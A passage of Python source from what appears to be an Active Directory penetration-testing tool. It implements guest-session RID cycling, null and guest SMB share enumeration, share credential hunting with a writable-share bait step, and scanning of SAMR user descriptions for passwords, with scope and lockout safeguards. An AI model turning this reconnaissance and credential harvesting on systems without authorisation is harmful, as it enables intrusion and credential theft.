        SID_TYPE_COMPUTER,
        rid_cycle_via,
    )
    from adscan_internal.services.smb_transport import (
        SMBAccessDeniedError,
        SMBAuthError,
        SMBConnectionError,
        SMBGuestSessionUnavailableError,
        SMBTransportError,
        smb_machine_with_fallback,
    )

    # RID cycling opens a guest session on the domain controller and reads the
    # LSA pipe: host work, so a controller the scope excludes (or keeps to
    # directory reads) gets no guest sign-in.
    if not pdc_share_host_in_scope(
        shell, domain, surface="smb_rid_cycling", what="RID cycling over a guest session"
    ):
        return

    try:
        max_rid = rid_max
        has_local_auth = local_auth

        config = _smb_config_for_guest(shell, domain)

        async def _drive(rid_end: int):
            async with smb_machine_with_fallback(config) as machine:
                return await rid_cycle_via(
                    machine,
                    domain_hint=domain,
                    rid_start=500,
                    rid_end=rid_end,
                    timeout=180,
                )

        marked_domain = mark_sensitive(domain, "domain")

        try:
            entries, status, error = run_on_new_loop(_drive(max_rid))
        except (SMBAuthError, SMBAccessDeniedError) as exc:
            from adscan_core.auth_attempt_guard import refusal_in_chain

            if isinstance(exc, SMBGuestSessionUnavailableError) or refusal_in_chain(exc):
                # The host has no guest access, or the guest sign-in was withheld
                # before the wire: a second attempt would get the same answer.
                print_warning(
                    f"RID cycling with a guest session is not possible on domain "
                    f"{marked_domain}: {exc}"
                )
                return
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            if not has_local_auth:
                execute_smb_rid_cycling(
                    shell, domain=domain, rid_max=rid_max, local_auth=True
                )
                return
            print_error(
                f"RID cycling denied with a guest session on domain {marked_domain}: {exc}"
            )
            return
        except (SMBConnectionError, SMBTransportError) as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"RID cycling connection error on domain {marked_domain}: {exc}"
            )
            return

        if status == "denied":
            print_error(
                f"RID cycling refused by the DC on domain {marked_domain} "
                f"(LSARPC denied). Detail: {error or '-'}"
            )
            return

        user_entries = [
            e for e in entries if e.sid_type in (SID_TYPE_USER, SID_TYPE_COMPUTER)
        ]

        if not user_entries:
            print_error(
                "Could not obtain usernames through RID cycling with a guest session on domain "
                f"{marked_domain}."
            )
            return

        print_success(
            f"RID cycling successful with a guest session on domain {marked_domain}"
        )

        if max_rid < 10000:
            print_info("Enumerating users by RID")
            try:
                expanded_entries, expanded_status, _ = run_on_new_loop(_drive(10000))
                if expanded_status == "done":
                    expanded_users = [
                        e
                        for e in expanded_entries
                        if e.sid_type in (SID_TYPE_USER, SID_TYPE_COMPUTER)
                    ]
                    if expanded_users:
                        user_entries = expanded_users
            except Exception as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)

        seen: set[str] = set()
        users: list[str] = []
        for e in user_entries:
            uname = e.name.strip()
            if not uname or uname in seen:
                continue
            seen.add(uname)
            users.append(uname)

        if users:
            shell.domains_data[domain]["auth"] = "guest"
            shell._write_user_list_file(
                domain,
                "users.txt",
                users,
                merge_existing=True,
                update_source="SMB RID cycling",
            )
            shell._postprocess_user_list_file(
                domain,
                "users.txt",
                source="smb_rid_cycling",
            )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_error("Error executing RID cycling.")
        print_exception(show_locals=False, exception=exc)


def run_null_shares(shell: Any, *, domain: str) -> None:
    """Run SMB share enumeration via a null session and render results."""
    if policy_settings.aims_at_domain_compromise(shell) and shell.domains_data[domain]["auth"] in [
        "auth",
        "pwned",
    ]:
        return

    if not pdc_share_host_in_scope(
        shell, domain, surface="smb_null_share_enumeration", what="Null-session share enumeration"
    ):
        return

    # Use the native aiosmb stack — pass username="" and credential="" so
    # _build_smb_config_for_host builds a proper null session SMBConfig.
    view_set = run_native_shares_view(
        shell,
        domain=domain,
        mode=SharesViewMode.LIVE,
        username="",
        credential="",
    )
    if view_set is not None:
        readable = [
            v for v in (getattr(view_set, "views", []) or [])
            if getattr(v, "is_readable_live", False)
        ]
        if readable:
            from adscan_internal.rich_output import print_success
            print_success(
                f"Null session readable shares: "
                f"{', '.join(mark_sensitive(v.name, 'text') for v in readable)}"
            )
    from adscan_core.reporting.unauthenticated_reach import REACHED_VIA_NULL_SESSION
    from adscan_internal.services.share_credential_provenance_service import (
        credential_less_share_read_scope,
    )

    # Every credential the post-enum hunt below finds/stores was read over
    # THIS null session — mark the ambient scope so the share-secret
    # provenance producers (share-secret review, AI triage) source their
    # edge from the token-filtered read-set and stamp reached_via, instead of
    # silently defaulting to the ordinary authenticated attribution.
    with credential_less_share_read_scope(REACHED_VIA_NULL_SESSION):
        _offer_share_credential_hunt(
            shell, domain=domain, username="", credential="", view_set=view_set
        )


def _resolve_guest_smb_targets(shell: Any, *, domain: str) -> tuple[list[str], str]:
    """Resolve target tokens for guest SMB enumeration.

    Order of precedence:
    1. Explicit `guest_smb_targets` configured by start_unauth.
    2. Legacy files (`enabled_computers_ips.txt`, then `smb/ips.txt`).
    3. Validated PDC/DC as a last fallback.
    """
    domain_data = (
        shell.domains_data.get(domain, {}) if hasattr(shell, "domains_data") else {}
    )
    configured = domain_data.get("guest_smb_targets")
    tokens: list[str] = []

    if isinstance(configured, list):
        tokens = [str(value).strip() for value in configured if str(value).strip()]
    elif isinstance(configured, str):
        tokens = [
            part.strip() for part in re.split(r"[,\s]+", configured) if part.strip()
        ]

    if tokens:
        return tokens, "configured"

    workspace_dir = getattr(shell, "current_workspace_dir", None) or os.getcwd()
    enabled_computers, enabled_source = ensure_enabled_computer_ip_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        domain_data,
    )
    if enabled_computers:
        return [enabled_computers], enabled_source

    smb_ips = domain_relpath(shell.domains_dir, domain, "smb", "ips.txt")
    if os.path.exists(smb_ips):
        return [smb_ips], "smb_ips_file"

    pdc_ip = str(domain_data.get("pdc", "")).strip()
    if pdc_ip:
        return [pdc_ip], "pdc_fallback"

    return [], "none"


def _normalize_smb_target_tokens(raw_value: Any) -> list[str]:
    """Normalize SMB target tokens from comma/space-separated input."""
    if isinstance(raw_value, (list, tuple, set)):
        source_tokens = [str(item).strip() for item in raw_value if str(item).strip()]
    else:
        raw = str(raw_value or "").strip()
        if not raw:
            return []
        source_tokens = [
            part.strip() for part in re.split(r"[,\s]+", raw) if part.strip()
        ]

    normalized: list[str] = []
    seen: set[str] = set()
    for token in source_tokens:
        key = token.casefold()
        if key in seen:
            continue
        seen.add(key)
        normalized.append(token)
    return normalized


def confirm_large_smb_target_scope(
    shell: Any,
    *,
    targets: list[str],
    prompt_context: str,
) -> bool:
    """Warn before enumerating a very large SMB target scope."""
    if getattr(shell, "auto", False):
        return True
    return confirm_large_target_scope(
        shell,
        targets=targets,
        threshold=_SMB_TARGET_SCOPE_WARNING_THRESHOLD,
        title="[bold yellow]⚠️  SMB Scope Warning[/bold yellow]",
        context_label=prompt_context,
        recommendation_lines=[
            "Large share enumeration scopes can generate significant noise and take a long time.",
            "Recommendation: narrow the scope to likely member servers or a smaller subnet first.",
        ],
        confirm_prompt="Continue with this SMB target scope?",
        default_confirm=False,
    )


def _set_guest_smb_targets(shell: Any, *, domain: str, targets: list[str]) -> None:
    """Persist guest SMB target tokens in domain runtime state."""
    domain_data = shell.domains_data.setdefault(domain, {})
    domain_data["guest_smb_targets"] = list(targets)


def _resolve_guest_targets_default_input(
    *,
    shell: Any,
    current_targets: list[str],
    pdc_ip: str | None,
) -> str:
    """Resolve default text shown for custom guest target input prompt."""
    path_like_current = any(
        str(token).endswith(".txt") or "/" in str(token) for token in current_targets
    )
    if current_targets and not path_like_current:
        return ", ".join(current_targets)
    shell_hosts = str(getattr(shell, "hosts", "") or "").strip()
    if shell_hosts:
        return shell_hosts
    return str(pdc_ip or "").strip()


def _maybe_override_guest_smb_targets(
    shell: Any,
    *,
    domain: str,
    current_targets: list[str],
    current_source: str,
) -> tuple[list[str], str]:
    """Offer an interactive target override for guest share enumeration."""
    if getattr(shell, "auto", False):
        return current_targets, current_source
    if is_non_interactive(shell):
        return current_targets, current_source

    selector = getattr(shell, "_questionary_select", None)
    if not callable(selector):
        return current_targets, current_source

    domain_data = (
        shell.domains_data.get(domain, {}) if hasattr(shell, "domains_data") else {}
    )
    pdc_ip = str(domain_data.get("pdc", "")).strip()
    enabled_computers = domain_relpath(
        shell.domains_dir, domain, "enabled_computers_ips.txt"
    )
    legacy_smb_ips = domain_relpath(shell.domains_dir, domain, "smb", "ips.txt")

    option_labels: list[str] = []
    option_actions: list[str] = []

    if os.path.exists(enabled_computers):
        option_labels.append("Use enabled domain computers file (Recommended)")
        option_actions.append("enabled_file")

    option_labels.append("Use current guest target set")
    option_actions.append("keep_current")

    option_labels.append("Enter custom ranges/IPs now")
    option_actions.append("custom_input")

    if pdc_ip:
        option_labels.append("Use only validated PDC/DC")
        option_actions.append("pdc_only")

    if os.path.exists(legacy_smb_ips):
        option_labels.append("Use legacy smb/ips.txt file")
        option_actions.append("legacy_file")

    default_idx = 0
    selected_idx = _prompt_events.ask_as("smb.maybe_override_guest_smb_targets.guest_smb_target_scope", selector)(
        "Guest SMB target scope:",
        option_labels,
        default_idx=default_idx,
    )
    if selected_idx is None:
        return current_targets, current_source
    if not isinstance(selected_idx, int) or not (
        0 <= selected_idx < len(option_actions)
    ):
        return current_targets, current_source

    action = option_actions[selected_idx]

    if action == "keep_current":
        return current_targets, current_source
    if action == "enabled_file":
        targets = [enabled_computers]
        _set_guest_smb_targets(shell, domain=domain, targets=targets)
        return targets, "enabled_computers_file"
    if action == "legacy_file":
        targets = [legacy_smb_ips]
        _set_guest_smb_targets(shell, domain=domain, targets=targets)
        return targets, "smb_ips_file"
    if action == "pdc_only" and pdc_ip:
        targets = [pdc_ip]
        _set_guest_smb_targets(shell, domain=domain, targets=targets)
        return targets, "pdc_fallback"
    if action == "custom_input":
        default_input = _resolve_guest_targets_default_input(
            shell=shell,
            current_targets=current_targets,
            pdc_ip=pdc_ip or None,
        )
        while True:
            raw_input = _prompt_events.ask_as("smb.maybe_override_guest_smb_targets.enter_smb_target_ranges", Prompt.ask)(
                Text(
                    "Enter SMB target ranges/IPs (comma/space-separated)",
                    style="cyan",
                ),
                default=default_input,
            ).strip()
            parsed_targets = _normalize_smb_target_tokens(raw_input)
            if not parsed_targets:
                print_warning(
                    "No valid SMB targets entered. Keeping the current guest target set."
                )
                return current_targets, current_source
            if not confirm_large_smb_target_scope(
                shell,
                targets=parsed_targets,
                prompt_context="Guest SMB target scope",
            ):
                print_info(
                    "Large SMB target scope rejected. Enter a narrower scope or keep the current one."
                )
                default_input = raw_input
                continue
            _set_guest_smb_targets(shell, domain=domain, targets=parsed_targets)
            shell.hosts = ", ".join(parsed_targets)
            return parsed_targets, "configured_custom"

    return current_targets, current_source


def run_guest_shares(shell: Any, *, domain: str) -> None:
    """Run SMB share enumeration via guest session and render results.

    Uses the native aiosmb stack.  load_target_entries expands file-based
    tokens (e.g. enabled_computers_ips.txt) to individual IP strings so
    run_native_shares_view can probe each host independently.
    """
    if policy_settings.aims_at_domain_compromise(shell) and shell.domains_data[domain]["auth"] in [
        "auth",
        "pwned",
    ]:
        return

    target_tokens, target_source = _resolve_guest_smb_targets(shell, domain=domain)
    target_tokens, target_source = _maybe_override_guest_smb_targets(
        shell,
        domain=domain,
        current_targets=target_tokens,
        current_source=target_source,
    )
    if not target_tokens:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(
            "No guest SMB targets available for domain "
            f"{marked_domain}. Configure targets first in start_unauth."
        )
        return

    guest_transport_username = resolve_smb_guest_username(shell=shell, domain=domain)

    # Expand each token: tokens can be file paths or direct IPs/hostnames.
    all_hosts: list[str] = []
    for token in target_tokens:
        expanded = load_target_entries(token)
        all_hosts.extend(sorted(expanded))
    all_hosts = _smb_hosts_in_scope(
        shell,
        all_hosts,
        domain=domain,
        surface="smb_guest_share_enumeration",
        what="Guest share enumeration",
    )

    if not all_hosts:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(
            f"No resolvable guest SMB hosts for domain {marked_domain} "
            f"after expanding target tokens (source: {target_source})."
        )
        return

    print_info(
        "Guest share enumeration (guest session, transport name "
        f"{mark_sensitive(guest_transport_username, 'user')}, not a domain account) "
        f"against {len(all_hosts)} host(s), source: {target_source}."
    )

    # The list passed the engagement scope above, at the start. Each host is
    # asked about again right before its shares are listed: this loop can run
    # for a long time and the scope can be narrowed meanwhile.
    share_gate = host_contact_gate(
        shell,
        all_hosts,
        surface="smb_guest_share_enumeration",
        what="Guest share enumeration",
        domain=str(domain or "").strip() or None,
    )
    for host_ip in all_hosts:
        if not share_gate.admits(host_ip):
            continue
        view_set = run_native_shares_view(
            shell,
            domain=domain,
            host=host_ip,
            mode=SharesViewMode.LIVE,
            username=guest_transport_username,
            credential="",
        )
        # Print a quick access summary so the operator immediately sees which
        # shares are readable/writable before the credential-hunt prompt fires.
        if view_set is not None:
            readable = [
                v for v in (getattr(view_set, "views", []) or [])
                if getattr(v, "is_readable_live", False)
            ]
            writable = [
                v for v in (getattr(view_set, "views", []) or [])
                if getattr(v, "is_writable_live", False)
            ]
            if readable or writable:
                from adscan_internal.rich_output import print_success
                access_parts = []
                if readable:
                    access_parts.append(
                        f"READ: {', '.join(mark_sensitive(v.name, 'text') for v in readable)}"
                    )
                if writable:
                    access_parts.append(
                        f"WRITE: {', '.join(mark_sensitive(v.name, 'text') for v in writable)}"
                    )
                print_success(
                    f"Guest access on {mark_sensitive(host_ip, 'hostname')}: "
                    + "  ·  ".join(access_parts)
                )
            else:
                print_info(
                    f"No readable shares found on {mark_sensitive(host_ip, 'hostname')} "
                    "with guest credentials."
                )
        from adscan_core.reporting.unauthenticated_reach import (
            REACHED_VIA_GUEST_SESSION,
        )
        from adscan_internal.services.share_credential_provenance_service import (
            credential_less_share_read_scope,
        )

        # Every credential the post-enum hunt below finds/stores was read over
        # THIS guest session — mark the ambient scope so the share-secret
        # provenance producers source their edge from the token-filtered
        # read-set and stamp reached_via, instead of silently attributing it
        # to the guest transport identity itself (e.g. the default "ADscan").
        with credential_less_share_read_scope(REACHED_VIA_GUEST_SESSION):
            _offer_share_credential_hunt(
                shell,
                domain=domain,
                username=guest_transport_username,
                credential="",
                view_set=view_set,
            )


def run_auth_shares(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    """Run authenticated SMB share enumeration and render results.

    Uses the native aiosmb stack.  Resolves the same target scope as the
    previous nxc path, then calls run_native_shares_view per host so
    each host gets its own premium share table.

    Execution seam of ``module:new_credential.share_access`` (the share
    collection re-run as ``username``; it also needs
    ``module:domain_collection.shares``): off, nothing is sent and the refusal
    is explained once.
    """
    from adscan_internal.services.scan_phases import (  # noqa: PLC0415
        NEW_CREDENTIAL_SHARE_ACCESS_CHECK_ID,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
    )

    if not gate_check_runner(shell, NEW_CREDENTIAL_SHARE_ACCESS_CHECK_ID):
        return
    if domain not in shell.domains:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(
            f"Domain '{marked_domain}' is not configured. Please add or select a valid domain."
        )
        return

    marked_username = mark_sensitive(username, "user")
    marked_domain = mark_sensitive(domain, "domain")
    workspace_dir = getattr(shell, "current_workspace_dir", None) or os.getcwd()
    scope_preference = resolve_domain_service_scope_preference(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
        prompt_title="Choose the target scope for SMB multi-host checks:",
    )
    targets_file, source = resolve_domain_service_target_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
        scope_preference=scope_preference,
    )
    if not targets_file:
        print_error(f"No host targets are available for domain {marked_domain}.")
        return

    targeting_notice = consume_service_targeting_fallback_notice(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        source=source,
    )
    if targeting_notice:
        print_info(targeting_notice)

    # Engagement scope before the 445 gate and the per-host enumeration: an
    # excluded host is neither probed nor enumerated, and is not counted below.
    all_hosts = _smb_hosts_in_scope(
        shell,
        load_target_entries(targets_file),
        domain=domain,
        surface="smb_share_enumeration",
        what="SMB share enumeration",
    )
    host_count = len(all_hosts)
    print_info(
        f"Checking share access as user {marked_username} in domain {marked_domain}"
    )
    print_info_debug(
        f"[smb] using domain target file source={source} "
        f"for {marked_domain}: {mark_sensitive(targets_file, 'path')}"
    )
    print_info(
        f"SMB share scope: {mark_sensitive(source, 'detail')} "
        f"({host_count} target(s))"
    )

    ordered_hosts = sorted(all_hosts)
    total_hosts = len(ordered_hosts)

    # Liveness re-gate on 445 — skip hosts down since the port scan and avoid
    # stalling the per-host loop on a hung host (mirrors the SMB privilege sweep).
    if total_hosts > 1:
        from adscan_internal.services.host_reachability_filter import (  # noqa: PLC0415
            filter_reachable_hosts_sync,
            print_reachability_summary,
            render_no_reachable_panel,
        )

        share_reach = filter_reachable_hosts_sync(
            ordered_hosts, port=445, scope_surface="smb_share_enumeration"
        )
        print_reachability_summary(share_reach, service_label="SMB")
        if not share_reach.reachable:
            render_no_reachable_panel(
                share_reach, operation_label="SMB Share Enumeration"
            )
            return
        ordered_hosts = list(share_reach.reachable)
        total_hosts = len(ordered_hosts)

    # Pre-mint ONE TGT for the whole multi-host share sweep and reuse its ccache
    # across hosts, so the secret touches the wire once instead of once per host
    # (scale + domain-lockout protection). SSOT: sweep_credential.
    # run_native_shares_view accepts a ``.ccache`` path in its ``credential`` slot.
    creds = getattr(shell, "current_creds", None) or {}
    share_auth_domain = creds.get("auth_domain") or domain
    share_kdc_ip = ""
    try:
        from adscan_internal.models.domain import resolve_dc_ip  # noqa: PLC0415

        share_kdc_ip = str(resolve_dc_ip(shell.domains_data.get(domain, {}) or {}) or "")
    except Exception:  # noqa: BLE001
        share_kdc_ip = ""
    from adscan_internal.services.sweep_credential import (  # noqa: PLC0415
        resolve_sweep_credential,
    )

    share_cred = resolve_sweep_credential(
        shell,
        domain=domain,
        username=username,
        password=password,
        auth_domain=share_auth_domain,
        kdc_ip=share_kdc_ip or None,
    )
    if not share_cred.ok:
        print_warning(
            share_cred.abort_reason
            or "SMB share enumeration aborted: credential pre-mint failed."
        )
        return
    share_secret = share_cred.ccache_path or share_cred.password or password

    # Collect every host's LIVE share view, then drive ONE consolidated premium
    # surface (overview panel + Step 1 writable-capture + Step 2 readable-hunt)
    # off the current user's effective access. The per-host inline action menu
    # (``_offer_share_credential_hunt``) is replaced by the consolidated flow so
    # the operator gets a single coherent surface across all hosts instead of a
    # blocking per-host menu. This path is ALWAYS live per-user — it never reads
    # the collector graph.
    # Shared circuit-breaker: abort the sweep the moment the audit credential is
    # locked out (or after consecutive logon failures) instead of re-asserting
    # the lockout against every remaining host. Protects the CUSTOMER's account
    # domain-wide — the same domain-lockout protection the pre-mint exists for,
    # extended to the rejection path the pre-mint cannot cover. SSOT: sweep_credential.
    from adscan_internal.services.sweep_credential import (  # noqa: PLC0415
        SweepLockoutGuard,
    )

    lockout_guard = SweepLockoutGuard()
    view_sets: list[Any] = []
    # The list passed the engagement scope at the start of the sweep. Each host
    # is asked about again right before its shares are listed, so a scope
    # narrowed while the sweep runs is honoured for the hosts not yet reached
    # (no sign-in, no listing, and no result recorded for them).
    share_gate = host_contact_gate(
        shell,
        ordered_hosts,
        surface="smb_share_enumeration",
        what="SMB share enumeration",
        domain=str(domain or "").strip() or None,
    )
    for index, host_ip in enumerate(ordered_hosts, start=1):
        if not share_gate.admits(host_ip):
            continue
        # Per-host progress so the operator knows more hosts follow before the
        # consolidated surface renders.
        print_info(
            f"SMB share enumeration host {index}/{total_hosts}: "
            f"{mark_sensitive(host_ip, 'host')}"
        )
        view_set = run_native_shares_view(
            shell,
            domain=domain,
            host=host_ip,
            mode=SharesViewMode.LIVE,
            username=username,
            credential=share_secret,
        )
        if view_set is not None:
            view_sets.append(view_set)

        decision = lockout_guard.record(
            host_ip, getattr(view_set, "live_error", None)
        )
        if decision.should_abort:
            print_panel(
                (
                    f"{decision.reason}\n\n"
                    f"Swept {index} of {total_hosts} host(s) as "
                    f"{mark_sensitive(f'{username}@{domain}', 'user')} before "
                    "aborting; the remaining "
                    f"{total_hosts - index} host(s) were skipped to protect the "
                    "account."
                ),
                title="SMB share sweep aborted — credential locked out / rejected",
                border_style="red",
            )
            break

    _render_live_share_exposure_surface(
        shell,
        domain=domain,
        username=username,
        password=password,
        view_sets=view_sets,
        guard=lockout_guard,
    )


def _render_live_share_exposure_surface(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    view_sets: list[Any],
    guard: Any | None = None,
) -> None:
    """Render the consolidated premium share-exposure surface (live per-user).

    Builds renderer rows from the LIVE per-host :class:`ShareViewSet` objects
    (current user's effective access, share ACL intersected with NTFS via SMB2
    MaximalAccess — already computed by the native probe), renders the premium
    overview panel with an "Effective for" column, then runs the shared Step 1
    (writable-share capture) and Step 2 (readable-share credential hunt)
    substeps. The substeps are source-agnostic: they operate on rows / explicit
    targets and carry the audit/CTF capture defaults unchanged.

    ``guard`` is the SAME :class:`~adscan_internal.services.sweep_credential.
    SweepLockoutGuard` the caller's live per-host share enumeration loop fed —
    one credential, one guard across the WHOLE sweep (enumeration + both
    substeps). If that loop already tripped it, both substeps skip instead of
    starting a fresh round of SMB auth attempts with a dead credential.
    """
    from adscan_internal.cli.smb_live_share_rows import build_live_share_rows  # noqa: PLC0415
    from adscan_internal.cli.share_exposure_phase import (  # noqa: PLC0415
        _run_readable_hunt_substep,
        _run_writable_capture_substep,
        _split_share_rows,
    )
    from adscan_core.output._attack_paths import (  # noqa: PLC0415
        render_smb_exposed_resources_panel,
    )

    domain_data = getattr(shell, "domains_data", {}).get(domain, {}) or {}
    principal_label = mark_sensitive(f"{username}@{domain}", "user")

    rows = build_live_share_rows(
        view_sets,
        domain_data=domain_data,
        current_principal_label=principal_label,
    )

    if not rows:
        print_empty_state(
            "accessible shares",
            cause=(
                "No host in scope exposed a share readable or writable by "
                f"{principal_label}."
            ),
            suggestions=[
                "Try a different credential or a host with a wider share surface.",
                "Verify reachability: nmap -p 445 <host>",
            ],
            icon="📂",
        )
        return

    try:
        render_smb_exposed_resources_panel(
            rows,
            domain=domain,
            via_column_header="Effective for",
            effective_note=True,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)

    writable, readable = _split_share_rows(rows)

    # Sub-steps are independent: a failure in one never aborts the other.
    # Pin BOTH substeps to the principal this live surface was computed for
    # (``username``/``password``) — NOT the domain's active credential. The
    # surface proved this user's effective access via SMB2 MaximalAccess; the
    # bait drop and credential loot must run as that same principal or they hit
    # permission-denied on shares only this user can reach.
    try:
        _run_writable_capture_substep(
            shell,
            domain=domain,
            writable=writable,
            domain_data=domain_data,
            username=username,
            credential=password,
            guard=guard,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    try:
        _run_readable_hunt_substep(
            shell,
            domain=domain,
            readable=readable,
            username=username,
            credential=password,
            guard=guard,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


def run_rid_cycling(shell: Any, *, domain: str) -> None:
    """Run RID cycling against PDC and write discovered users list."""
    if policy_settings.aims_at_domain_compromise(shell) and shell.domains_data[domain]["auth"] in [
        "auth",
        "pwned",
    ]:
        return

    print_operation_header(
        "RID Cycling Enumeration",
        details={
            "Domain": domain,
            "PDC": shell.domains_data[domain]["pdc"],
            "Method": "Guest Session",
            "Output": f"domains/{domain}/smb/smb_rid.log",
        },
        icon="🔢",
    )

    print_info_debug("Native LSARPC RID cycling · guest session · RID 500..2000")
    execute_smb_rid_cycling(shell, domain=domain, rid_max=2000, local_auth=False)


def _display_user_descriptions_with_rich(
    shell: Any, user_descriptions: dict[str, str]
) -> None:
    """Display user descriptions in a Rich table.

    Args:
        shell: Shell instance with display helpers.
        user_descriptions: Dictionary mapping username -> description.
    """
    # Use shell's display helper if available, otherwise use our own
    display_helper = getattr(shell, "_display_ldap_descriptions_with_rich", None)
    if callable(display_helper):
        display_helper(user_descriptions)
        return

    # Fallback: create our own Rich table
    table = Table(
        title="[bold cyan]User Descriptions Found[/bold cyan]",
        header_style="bold magenta",
        box=rich.box.SIMPLE_HEAVY,
    )
    table.add_column("Username", style="cyan")
    table.add_column("Description", style="yellow")

    for username, description in sorted(user_descriptions.items()):
        marked_username = mark_sensitive(username, "user")
        marked_description = mark_sensitive(description, "password")
        table.add_row(marked_username, marked_description)

    shell.console.print(Panel(table, border_style="bright_blue"))


def run_smb_descriptions(shell: Any, *, domain: str) -> None:
    """Search for user descriptions in a target domain via native SAMR.

    Migrated from netexec ``smb --users`` to a native aiosmb SMB connection +
    :func:`native_samr_service.fetch_samr_user_details_via`. The legacy
    NetExec stdout was previously fed straight into
    :func:`parse_smb_user_descriptions`; here we synthesise an equivalent
    text block from the native SAMR records so the downstream Rich rendering
    and the description review stay byte-identical with the legacy path.
    """

    from adscan_internal.services.native_samr_service import (
        enumerate_samr_users_via,
        fetch_samr_user_details_via,
    )

    domain_data = shell.domains_data.get(domain, {}) or {}
    pdc = str(domain_data.get("pdc") or "").strip()
    if not pdc:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(
            f"PDC missing for domain {marked_domain}; cannot run SAMR descriptions."
        )
        return

    marked_domain = mark_sensitive(domain, "domain")
    marked_auth_type = mark_sensitive(domain_data.get("auth") or "unauth", "domain")
    print_info(
        f"Searching for descriptions in domain {marked_domain} with a {marked_auth_type} session (native SAMR)"
    )

    async def _run() -> tuple[list, str, str | None]:
        ctx = await _open_native_smb_for_auth_or_null(shell, domain)
        async with ctx as machine:
            users, status, error = await enumerate_samr_users_via(
                machine, domain_hint=domain, max_users=500
            )
            if status != "done" or not users:
                return users, status, error
            users, desc_status, desc_err = await fetch_samr_user_details_via(
                machine,
                users=users,
                domain_hint=domain,
                max_concurrency=8,
                timeout=120,
            )
            return users, desc_status, desc_err

    try:
        users, status, error = run_on_new_loop(_run())
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_error("Error executing native SAMR for SMB descriptions.")
        print_exception(show_locals=False, exception=exc)
        return

    if status == "denied":
        print_warning(
            f"SAMR descriptions denied on {marked_domain} (likely RestrictAnonymousSAM=1 "
            f"or non-privileged session). Detail: {error or '-'}"
        )
        return
    if status == "error":
        print_error(f"SAMR descriptions failed on {marked_domain}: {error or '-'}")
        return
    if not users:
        print_warning(f"No SMB descriptions found for domain {marked_domain}.")
        return

    domain_label = domain.split(".")[0].upper() or domain.upper()
    synthetic_output = _format_descriptions_as_netexec(
        pdc=pdc, domain_label=domain_label, users=users
    )

    user_descriptions = parse_smb_user_descriptions(synthetic_output)
    if not user_descriptions:
        user_descriptions = {
            u.username: (u.description or u.comment or u.full_name or "")
            for u in users
            if (u.description or u.comment or u.full_name)
        }

    if not user_descriptions:
        print_warning(f"No user descriptions present in domain {marked_domain}.")
        return

    print_success(
        f"Parsed {len(user_descriptions)} user description(s) from SAMR for domain {marked_domain}."
    )

    _display_user_descriptions_with_rich(shell, user_descriptions)

    workspace_cwd = shell._get_workspace_cwd()
    smb_dir = domain_path(workspace_cwd, shell.domains_dir, domain, shell.smb_dir)
    os.makedirs(smb_dir, exist_ok=True)
    descriptions_file = os.path.join(smb_dir, "smb_descriptions.log")
    with open(descriptions_file, "w", encoding="utf-8") as desc_file:
        for user, desc in sorted(user_descriptions.items()):
            desc_file.write(f"{user}  {desc}\n")
    print_info_verbose(
        f"[smb-desc] Saved SMB descriptions to {descriptions_file} for password analysis"
    )
    from adscan_internal.cli.ldap import _analyze_descriptions_for_passwords

    cred_fields = {
        sam: {"description": desc}
        for sam, desc in user_descriptions.items()
        if desc
    }
    if cred_fields:
        try:
            _analyze_descriptions_for_passwords(
                shell, descriptions_file, cred_fields, domain
            )
        except Exception as analysis_exc:  # noqa: BLE001
            telemetry.capture_exception(analysis_exc)
            print_exception(exception=analysis_exc)
            print_warning(f"SMB description analysis failed: {analysis_exc}")

    try:
        log_path_abs = domain_path(
            shell._get_workspace_cwd(), shell.domains_dir, domain, "smb"
        )
        os.makedirs(log_path_abs, exist_ok=True)
        with open(
            os.path.join(log_path_abs, "null_descriptions.log"), "w", encoding="utf-8"
        ) as fh:
            fh.write(synthetic_output)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[smb-desc] failed to persist null_descriptions.log: {exc}")


def execute_password_policy(shell: Any, *, domain: str) -> None:
    """Display the domain password policy from ADscan's native posture data.

    The default domain password policy is already fetched and persisted over
    LDAP by the posture system (``PasswordPolicySnapshot``). This reads that
    snapshot and renders it — no subprocess tool is spawned. When the policy is
    not yet cached, the idempotent posture freshness guard runs an authenticated
    live read first.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Target domain.
    """
    try:
        from adscan_internal.models.domain import resolve_dc_ip
        from adscan_internal.services.domain_posture import get_posture
        from adscan_internal.services.posture_orchestration import (
            ensure_posture_fresh,
        )
        from adscan_internal.services.posture_probe import ProbePhase
        from adscan_internal.services.async_bridge import run_async_sync

        domain_entry = (
            shell.domains_data.get(domain, {})
            if hasattr(shell, "domains_data")
            else {}
        )
        dc_ip = resolve_dc_ip(domain_entry or {})
        creds = (
            shell._build_probe_credentials(domain)
            if hasattr(shell, "_build_probe_credentials")
            else None
        )

        # Ensure the native posture holds a fresh password policy. Best-effort:
        # a probe failure never aborts the display — we render whatever snapshot
        # is already cached (if any).
        if dc_ip:
            try:
                run_async_sync(
                    ensure_posture_fresh(
                        shell,
                        domain=domain,
                        dc_ip=str(dc_ip),
                        creds=creds,
                        phase=ProbePhase.AUTH if creds is not None else None,
                    )
                )
            except Exception as probe_exc:  # noqa: BLE001 - best-effort guard
